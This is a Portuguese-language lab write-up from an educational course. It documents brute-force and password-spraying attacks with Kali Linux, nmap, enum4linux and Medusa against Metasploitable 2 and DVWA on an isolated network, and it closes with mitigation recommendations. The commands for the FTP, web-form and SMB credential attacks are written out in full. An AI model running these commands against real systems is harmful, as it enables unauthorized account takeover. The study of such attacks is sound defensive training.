# Simulação de Ataques de Força Bruta com Kali Linux e Medusa

> ⚠️ **Aviso Legal:** Este projeto foi desenvolvido exclusivamente para fins educacionais em ambiente de laboratório isolado e controlado, como parte do desafio prático da **DIO (Digital Innovation One)**. As técnicas documentadas aqui não devem ser utilizadas contra sistemas sem autorização prévia.

## 📋 Sobre o Projeto

Este repositório documenta a montagem de um laboratório vulnerável no Oracle VirtualBox e a execução controlada de ataques de força bruta e *password spraying* com **Kali Linux** e **Medusa** contra **Metasploitable 2** e **DVWA**, incluindo reconhecimento, validação de acessos, análise de comportamento da ferramenta e recomendações de mitigação.

---

## 🛠️ Ambiente e Reconhecimento

O ambiente foi configurado em duas máquinas virtuais conectadas em rede isolada (*Host-Only*):

| Máquina | Função | Sistema / Aplicação | Endereço IP |
| :--- | :--- | :--- | :--- |
| Atacante | Execução dos testes | Kali Linux | Rede `192.168.56.0/24` |
| Alvo | Ambiente vulnerável | Metasploitable 2 / DVWA | `192.168.56.101` |

### Verificação de IP e Conectividade

Confirmação do IP do alvo (`eth0: 192.168.56.101/24`) e teste de conectividade a partir do Kali Linux:

```bash
# No Metasploitable 2
ip a

# No Kali Linux
ping -c 3 192.168.56.101
```

![IP do Metasploitable 2](images/01-metasploitable-ip.png)
![Teste de conectividade com ping](images/02-kali-ping.jpg)

### Mapeamento de Portas e Serviços com Nmap

Foi executado um scan direcionado com detecção de versões (`-sV`) nas portas de interesse:

```bash
nmap -sV -p 21,22,80,445,139 192.168.56.101
```

| Porta | Estado | Serviço | Versão Identificada |
| :--- | :--- | :--- | :--- |
| `21/tcp` | open | ftp | `vsftpd 2.3.4` |
| `22/tcp` | open | ssh | `OpenSSH 4.7p1 Debian 8ubuntu1` |
| `80/tcp` | open | http | `Apache httpd 2.2.8 ((Ubuntu) DAV/2)` |
| `139/tcp` | open | netbios-ssn | `Samba smbd 3.X - 4.X` |
| `445/tcp` | open | netbios-ssn | `Samba smbd 3.X - 4.X` |

![Scan Nmap](images/03-nmap-scan.jpg)

---

## 🎯 Cenários de Ataque

### 1. Força Bruta em FTP

Foram criadas duas wordlists simples ([users.txt](wordlists/users.txt) e [pass.txt](wordlists/pass.txt)) e executado o Medusa com o módulo `ftp`:

```bash
echo -e "user\nmsfadmin\nadmin\nroot" > users.txt
echo -e "123456\npassword\nqwerty\nmsfadmin" > pass.txt

medusa -h 192.168.56.101 -U users.txt -P pass.txt -M ftp -t 6
```

**Flags utilizadas:**
- `-h`: IP do alvo.
- `-U` / `-P`: listas de usuários e senhas.
- `-M ftp`: módulo do protocolo FTP.
- `-t 6`: 6 threads simultâneas.

**Resultado:** O Medusa encontrou a credencial válida `msfadmin:msfadmin` (`[SUCCESS]`).

![Medusa FTP](images/04-medusa-ftp.jpg)

**Validação de acesso:**
```bash
ftp 192.168.56.101
```
Autenticação confirmada com retorno `230 Login successful.`.

![Validação FTP](images/05-validacao-ftp.jpg)

---

### 2. Formulário Web (DVWA) — Inspeção e Análise de Módulo no Medusa

Acessando `http://192.168.56.101/dvwa/login.php` e inspecionando a requisição `POST` na aba *Network* do navegador (*DevTools*), foram identificados os campos do formulário de login: `username`, `password` e `Login=Login`.

![Tela de Login DVWA](images/06-dvwa-login.png)
![Inspeção DevTools DVWA](images/07-dvwa-devtools.jpg)

#### Execução com `-M http` e Troubleshooting
Durante o teste inicial utilizando o módulo `http`:

```bash
medusa -h 192.168.56.101 -U users.txt -P pass.txt -M http \
  -m PAGE:'/dvwa/login.php' \
  -m FORM:'username=^USER^&password=^PASS^&Login=Login' \
  -m 'FAIL=Login failed' -t 6
```

O Medusa exibiu alertas `WARNING: Invalid method: PAGE. / FORM. / FAIL=Login failed.` e marcou todas as combinações como `[SUCCESS]` (falsos positivos).

![Execução Medusa módulo http](images/08-medusa-dvwa-http.jpg)

Consultando a ajuda do módulo na versão instalada (`Medusa v2.3`):

```bash
medusa -M http -q
```

Foi possível confirmar que o módulo `http` aceita apenas parâmetros de autenticação HTTP (`USER-AGENT`, `DIR`, `METHOD`, `AUTH` para `BASIC/DIGEST/NTLM`, `CUSTOM-HEADER`, `DOMAIN`), e **não** parâmetros de formulário HTML (`PAGE`, `FORM`, `FAIL`). Para ataques em formulários web no Medusa, o módulo apropriado é o **`web-form`**.

![Ajuda do módulo http do Medusa](images/10-medusa-http-help.jpg)

#### Validação de Acesso no DVWA
O acesso à aplicação (`http://192.168.56.101/dvwa/index.php`) foi validado com as credenciais padrão `admin` / `password` (`You have logged in as 'admin'`).

![Validação de acesso DVWA](images/09-validacao-dvwa.jpg)

---

### 3. Enumeração de Usuários e Password Spraying em SMB

#### Enumeração com `enum4linux`
```bash
enum4linux -a 192.168.56.101 | tee enum4_output.txt
```
A enumeração identificou o workgroup `WORKGROUP`, o host `METASPLOITABLE` e a permissão de sessão nula (*null session* com usuário e senha em branco).

![Enumeração SMB com enum4linux](images/11-enum4linux.jpg)

#### Password Spraying com Medusa (`smbnt`)
Foram geradas listas reduzidas ([smb_users.txt](wordlists/smb_users.txt) e [senhas_spray.txt](wordlists/senhas_spray.txt)) e executado o módulo `smbnt`:

```bash
echo -e "user\nmsfadmin\nservice" > smb_users.txt
echo -e "password\n123456\nWelcome123\nmsfadmin" > senhas_spray.txt

medusa -h 192.168.56.101 -U smb_users.txt -P senhas_spray.txt -M smbnt -t 2 -T 50
```

**Resultado:** Credencial válida encontrada — `User: msfadmin` | `Password: msfadmin` (`[SUCCESS (ADMIN$ - Access Allowed)]`).

![Password Spraying SMB com Medusa](images/12-medusa-smb.jpg)

#### Validação de Acesso com `smbclient`
```bash
smbclient -L //192.168.56.101 -U msfadmin
```
Após a autenticação com a senha `msfadmin`, foram listados os compartilhamentos disponíveis (`print$`, `tmp`, `opt`, `IPC$`, `ADMIN$`, `msfadmin`), confirmando o serviço `Samba 3.0.20-Debian` com suporte a SMB1.

![Validação SMB com smbclient](images/13-validacao-smb.jpg)

---

## 🛡️ Recomendações de Mitigação

| Serviço / Vetor | Vulnerabilidades Observadas | Medidas Recomendadas |
| :--- | :--- | :--- |
| **Autenticação Geral** | Credenciais padrão/fracas (`msfadmin:msfadmin`, `admin:password`) e ausência de limite de tentativas | Impor política de senhas fortes, remover contas/senhas padrão, configurar bloqueio temporário (*account lockout*) e adotar **MFA**. |
| **FTP (`vsftpd`)** | Protocolo sem criptografia e sujeito a força bruta | Migrar para **SFTP** ou **FTPS**, restringir acesso via firewall e utilizar `fail2ban` para bloqueio automático de IPs. |
| **Aplicação Web (DVWA)** | Formulário de login sem proteção contra automação | Implementar **rate limiting**, CAPTCHA após falhas consecutivas, tokens anti-CSRF e monitoramento via WAF. |
| **SMB (Portas 139/445)** | *Null sessions*, SMBv1 ativo e acesso ao compartilhamento administrativo `ADMIN$` | Desabilitar SMBv1 e sessões nulas, restringir as portas 139/445 à rede interna autorizada e auditar logs de falha de logon. |

---

## 📚 Referências
- [Kali Linux](https://www.kali.org/)
- [Medusa Documentation](http://www.foofus.net/jmk/medusa/medusa.html)
- [Nmap Reference Guide](https://nmap.org/book/)
- [DVWA – Damn Vulnerable Web Application](http://www.dvwa.co.uk/)
